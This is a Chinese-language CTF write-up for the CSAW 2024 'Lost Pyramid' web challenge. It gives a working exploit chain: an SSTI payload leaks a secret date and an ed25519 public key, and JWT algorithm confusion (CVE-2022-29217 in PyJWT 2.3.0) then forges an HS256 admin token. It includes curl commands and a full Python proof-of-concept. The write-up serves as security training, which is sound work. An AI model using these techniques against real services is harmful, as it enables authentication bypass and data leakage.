# Lost Pyramid — Writeup (CSAW CTF 2024 Quals)

## 题目信息
- **比赛：** CSAW CTF 2024 Qualification Round
- **类别：** web
- **分值：** N/A
- **作者：** cpan57
- **协议/端口：** http / 8050
- **Flag：** `***REDACTED***`

> 题目描述：*"a massive sandstorm revealed this pyramid that has been lost (J)ust over 3300 years.. I'm interested in (W)here the (T)reasure could be?"*
> 提示中的 (J)(W)(T) 暗示本题核心是 **JWT** 攻击。

## 漏洞总览 (TL;DR)

本题是两个漏洞的串联：

1. **SSTI（Server-Side Template Injection）** — `/scarab_room` 端点用 `render_template_string(..., **globals())` 渲染用户输入，把所有全局变量注入模板上下文。输入过滤虽严，但保留了大括号 `{` `}`，因此可以用 `{{ KINGSDAY }}` / `{{ PUBLICKEY }}` 直接泄露这两个关键值。
2. **JWT 算法混淆（Algorithm Confusion, CVE-2022-29217）** — 服务端用 EdDSA（非对称）签发 token，但解码时用 `algorithms=jwt.algorithms.get_default_algorithms()`（允许全部算法）。配合旧版 PyJWT 2.3.0，攻击者可把算法改成 HS256（对称），并用**泄露的公钥作为 HMAC 密钥**来伪造签名。

链路：`SSTI 泄露 KINGSDAY + PUBLICKEY` → `用公钥当 HMAC secret，HS256 伪造 JWT(ROLE=royalty, CURRENT_DATE=KINGSDAY)` → `替换 pyramid cookie 访问 /kings_lair` → flag。

---

## 环境准备

题目以 Docker 提供（gunicorn 监听 8050）。本地起服务：

```bash
cd "target/Lost Pyramid"
docker build -t lost-pyramid:latest .
docker run -d -p 8050:8050 lost-pyramid:latest
# 访问 http://localhost:8050/
```

源码在 `app.py`，依赖见 `requirements.txt`，关键依赖：

```
PyJWT==2.3.0      # 关键：旧版，存在 CVE-2022-29217
cryptography==43.0.0
Flask==3.0.3
```

> ⚠️ **必须用 PyJWT 2.3.0 来伪造 token。** 2.4.0+ 修复了算法混淆，会拒绝把非对称公钥当作 HMAC 密钥使用。这也是题目特意锁定旧版的原因。

---

## 源码关键点

### 1. 签发 token（`/entrance`）— 用 EdDSA + 私钥

```python
payload = {
    "ROLE": "commoner",                       # 普通身份
    "CURRENT_DATE": f"{current_date}_AD",     # 例如 30_08_2026_AD
    "exp": datetime.datetime.now(datetime.timezone.utc) + datetime.timedelta(days=(365*3000))
}
token = jwt.encode(payload, PRIVATE_KEY, algorithm="EdDSA")  # 非对称签名
response.set_cookie('pyramid', token)
```

### 2. 校验 token（`/kings_lair`）— 漏洞所在

```python
token = request.cookies.get('pyramid')
decoded = jwt.decode(token, PUBLICKEY, algorithms=jwt.algorithms.get_default_algorithms())
if decoded.get("CURRENT_DATE") == KINGSDAY and decoded.get("ROLE") == "royalty":
    return render_template('kings_lair.html')   # 返回 flag 页面
```

两个判定条件：`ROLE == "royalty"` 且 `CURRENT_DATE == KINGSDAY`。
`KINGSDAY` 是环境变量（Dockerfile 中 `ENV KINGSDAY="03_07_1341_BC"`），客户端不可见。
注意解码时 `algorithms=` 传入了**全部默认算法**（含 HS256），且 key 用的是 `PUBLICKEY`——这正是算法混淆的入口。

### 3. SSTI 入口（`/scarab_room`）

```python
name = request.form.get('name')
kings_safelist = ['{','}', '𓁹', '𓆣', /* 一堆埃及象形文字 */]
name = ''.join([char for char in name if char.isalnum() or char in kings_safelist])
return render_template_string('...'+ name + '...', name=name, **globals())
```

- 用户输入 `name` 直接拼进模板字符串（`+ name +`），是经典 SSTI。
- 字符过滤只保留：**字母数字** + 安全列表（`{` `}` 及若干埃及象形文字）。
- 由于 `{` `}` 被保留，可以写 `{{ 表达式 }}`。
- 模板渲染时传入了 `**globals()`，因此模板上下文里能访问到所有全局变量，包括 `KINGSDAY`、`PUBLICKEY`、`PRIVATE_KEY` 等。
- ⚠️ 注意：`PRIVATE_KEY` 含下划线 `_`，会被过滤掉无法直接泄露；但 `PUBLICKEY`（无下划线）和 `KINGSDAY` 可泄露。这其实是出题人故意设计——逼你走「公钥混淆」而非直接用私钥。

---

## 解题步骤

### Step 1 — SSTI 泄露 KINGSDAY 与 PUBLICKEY

向 `/scarab_room` POST 表单 `name={{ KINGSDAY }}`：

```bash
curl -s -X POST http://localhost:8050/scarab_room \
  -d "name={{ KINGSDAY }}" | grep -i scarab
```

返回页面会显示：`Welcome to the Scarab Room, 03_07_1341_BC 𓁹𓁹𓁹`

→ 得到 **KINGSDAY = `03_07_1341_BC`**

再 POST `name={{ PUBLICKEY }}`：

```bash
curl -s -X POST http://localhost:8050/scarab_room \
  -d "name={{ PUBLICKEY }}" | grep -i scarab
```

→ 得到 **PUBLICKEY（SSH 格式 ed25519 公钥）**：
```
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIPIeM72Nlr8Hh6D1GarhZ/DCPRCR1sOXLWVTrUZP9aw2
```

> 也可用 `{{ config }}`、`{{ settings }}` 探测其它信息，但解题只需上面两个值。

### Step 2 — 理解为什么「公钥当 HMAC 密钥」可行（CVE-2022-29217）

CVE-2022-29217 / [GHSA-ffqj-6fqr-9h24](https://github.com/advisories/GHSA-ffqj-6fqr-9h24) 描述：
> 当应用用 `algorithms=jwt.algorithms.get_default_algorithms()` 时，攻击者可把 alg 从非对称（RS256/EdDSA…）切换为对称（HS256），并用**公开已知的公钥**当 HMAC 密钥签名，服务端校验时用的是同一把公钥——签名自然通过。

PyJWT 的修复策略是：对 HMAC 算法检查 key 是否「长得像」非对称公钥并拒绝。但**只对 `ssh-rsa` 这类做检查**；而 **从 PyJWT 2.0.0 起对 ed25519 支持以 `ssh-` 开头的公钥**，恰恰绕过了 HMAC 的 key 检查——也就是说 `ssh-ed25519` 开头的公钥**可以**被当作 HMAC 密钥。

本题用的正是 ed25519 公钥（`ssh-ed25519 ...`），且服务端锁定 PyJWT 2.3.0（≤ 2.4.0 修复前），三者齐备，算法混淆成立。

### Step 3 — 用旧版 PyJWT 伪造 HS256 token

把泄露到的公钥**原样**（保留 `ssh-ed25519 ...` 整行及末尾换行）写入文件 `ssh-key.pub`，再用 **PyJWT 2.3.0** 签名：

```bash
# 建立与题目相同版本的隔离环境（关键！）
python3 -m venv venv
source ./venv/bin/activate
pip3 install "PyJWT==2.3.0" "cryptography==43.0.0"
```

`solve.py`：

```python
import jwt

# 把泄露到的公钥原样读入（字节），这正好等于服务端 PUBLICKEY 的内容
with open("ssh-key.pub", "rb") as f:
    pub_key_bytes = f.read()

# 伪造 payload：满足 ROLE==royalty 与 CURRENT_DATE==KINGSDAY
payload = {
    "ROLE": "royalty",
    "CURRENT_DATE": "03_07_1341_BC",   # 泄露到的 KINGSDAY
    "exp": 96333638593                  # 一个很远的未来时间戳，避免 exp 校验失败
}

# 用公钥当 HMAC secret，HS256 签名 —— 算法混淆
forged = jwt.encode(payload, pub_key_bytes, algorithm="HS256")
print(forged)
```

运行：

```bash
python3 solve.py
# 输出形如：
# eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9.eyJST0xFIjoicm95YWx0eSIsIkNVUlJFTlRfREFURSI6IjAzXzA3XzEzNDFfQkMiLCJleHAiOjk2MzMzNjM4NTkzfQ.xxxxxxxxxxxxxxxxxxxxxxxxx
```

> 要点：
> - 密钥必须是**服务端 `PUBLICKEY` 变量的原始字节**，即 `public_key.pub` 文件的完整内容（含 `ssh-ed25519` 前缀与结尾换行）。换行/空格差一个字节签名都会变，导致校验失败。
> - 必须用 PyJWT 2.3.0；2.4.0+ 会报 `The specified key is an asymmetric key or x509 certificate and should not be used as an HMAC secret`。
> - `exp` 要设到未来；`CURRENT_DATE` 要严格等于 `KINGSDAY`（注意带 `_BC` 后缀，不是 `_AD`）。

### Step 4 — 替换 cookie 访问 /kings_lair

把伪造的 JWT 设为 `pyramid` cookie 访问 `/kings_lair`：

```bash
TOKEN="eyJ0eXAiOiJKV1QiLCJhbGciOiJIUzI1NiJ9...."   # 上一步输出
curl -s http://localhost:8050/kings_lair --cookie "pyramid=$TOKEN"
```

或用浏览器：先访问 `http://localhost:8050/entrance` 拿到初始 cookie，再用开发者工具（Application → Cookies）把 `pyramid` 的值替换为伪造 token，刷新 `/kings_lair`。

页面返回 `<h1> ***REDACTED*** </h1>` —— 即 flag。

```bash
# 一行自动提取 flag（已脱敏示例）
curl -s http://localhost:8050/kings_lair --cookie "pyramid=$TOKEN" \
  | grep -oE '<h1>.*</h1>'
# <h1> ***REDACTED*** </h1>
```

---

## 完整 PoC 脚本

```python
#!/usr/bin/env python3
# 依赖：PyJWT==2.3.0, cryptography==43.0.0
# 用法：python3 exploit.py http://localhost:8050
import sys, re, requests, jwt

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost:8050"

def leak(varname):
    r = requests.post(f"{BASE}/scarab_room", data={"name": "{{ %s }}" % varname})
    # 页面里 "Welcome to the Scarab Room, <VALUE> 𓁹" 之间即泄露值
    m = re.search(r"Scarab Room,\s*(.*?)\s*𓁹", r.text)
    return m.group(1) if m else None

kingsday = leak("KINGSDAY")            # 03_07_1341_BC
pubkey   = leak("PUBLICKEY")           # ssh-ed25519 AAAA...
print("[+] KINGSDAY  =", kingsday)
print("[+] PUBLICKEY =", pubkey)

assert kingsday and pubkey and pubkey.startswith("ssh-ed25519"), "leak failed"

# 公钥原样作为 HMAC secret（与服务端 PUBLICKEY 字节一致，含末尾换行）
key_bytes = (pubkey + "\n").encode()

payload = {
    "ROLE": "royalty",
    "CURRENT_DATE": kingsday,         # 必须 == KINGSDAY
    "exp": 96333638593,               # 远期时间戳
}
forged = jwt.encode(payload, key_bytes, algorithm="HS256")
print("[+] forged JWT =", forged)

# 用伪造 token 访问 /kings_lair
r = requests.get(f"{BASE}/kings_lair", cookies={"pyramid": forged})
print(r.status_code)
flag = re.search(r"<h1>\s*(.*?)\s*</h1>", r.text)
print("[+] FLAG =", flag.group(1) if flag else r.text[:200])
```

---

## 关键技巧与踩坑

1. **SSTI 过滤不彻底**：过滤白名单里保留了 `{` `}`，导致 `{{ }}` 可用；又因传入了 `**globals()`，全局变量名只要不含被过滤字符（如 `_`）就能直接打印。`PRIVATE_KEY` 含下划线无法泄露，被迫走公钥混淆路线——这是出题人的设计。
2. **算法混淆对 ed25519 有效**：HMAC key 检查只挡 `ssh-rsa`，不挡 `ssh-ed25519`；这是解题的「最后一公里」认知。若用 `jwt_tool` 的 `-pk` 模式默认会把公钥转 PEM，反而签名不上——必须用**原始 SSH 文本字节**。
3. **PyJWT 版本严格**：客户端伪造也必须装 2.3.0；新版直接拒绝把非对称公钥当 HMAC 密钥。
4. **CURRENT_DATE 要带 `_BC` 后缀**：KINGSDAY = `03_07_1341_BC`，与初始 token 里的 `07_09_2024_AD` 格式不同，注意区分，不能照抄 `_AD`。
5. **`exp` 必须设到未来**，否则会触发 `jwt.ExpiredSignatureError`（401）。
6. **密钥字节须完全一致**：包含 `ssh-ed25519 ` 前缀和文件末尾换行，多一个空格/少一个换行都会签名失败。

## 参考
- CVE-2022-29217 / GHSA-ffqj-6fqr-9h24（PyJWT 算法混淆）
- PyJWT 2.0.0+ 对 `ssh-` 开头 ed25519 公钥的支持说明
- ShellUnease / squ1rrel / mblunt 等公开 writeup